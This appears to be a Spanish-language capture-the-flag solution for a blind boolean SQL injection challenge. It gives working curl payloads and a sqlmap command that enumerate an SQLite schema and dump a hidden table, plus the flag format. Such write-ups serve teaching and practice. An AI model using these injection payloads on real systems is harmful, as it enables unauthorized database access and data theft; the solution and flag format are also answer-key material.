# Solución: Blind SQLi: The Dark Side

## Vector de ataque

El formulario de login (`POST /`) concatena `username` y `password` en su consulta SQL. Los errores de
SQL no se muestran; la única señal es la página que vuelve: `Login successful! Welcome back.` o
`Login failed!`. Es una inyección SQL ciega booleana. La flag está en una tabla que la aplicación no
usa nunca, así que primero hay que enumerar el esquema.

## Herramientas

- `curl` o un script corto; o `sqlmap`

## Pasos

### 1. Confirmar el oráculo

```bash
curl -s -d "username=nobody' OR 1=1--&password=x" http://OBJETIVO/ | grep -o 'Welcome back'   # verdadero
curl -s -d "username=nobody' OR 1=2--&password=x" http://OBJETIVO/ | grep -o 'Login failed'   # falso
```

### 2. Enumerar el esquema

Haz preguntas de sí o no sobre `(SELECT group_concat(name) FROM sqlite_master WHERE type='table')`,
carácter a carácter:

```bash
curl -s -d "username=nobody' OR unicode(substr((SELECT group_concat(name) FROM sqlite_master WHERE type='table'),1,1))>=100--&password=x" http://OBJETIVO/
```

Las tablas son `users` y `shadow_messages`. Las columnas de la segunda salen de
`pragma_table_info('shadow_messages')`: `id`, `author`, `message`.

### 3. Extraer el mensaje

La misma técnica sobre `(SELECT message FROM shadow_messages)`. Con sqlmap:

```bash
sqlmap -u http://OBJETIVO/ --data "username=a&password=b" -p username --technique=B --dbms=sqlite \
       -T shadow_messages --dump --batch
```

## La flag

El mensaje que dejó el atacante termina con la flag. Se genera para cada instancia del reto:
`CTF{Bl1nd_Sql_Inj3cti0n_1s_Fun_<16 caracteres hexadecimales>}`.
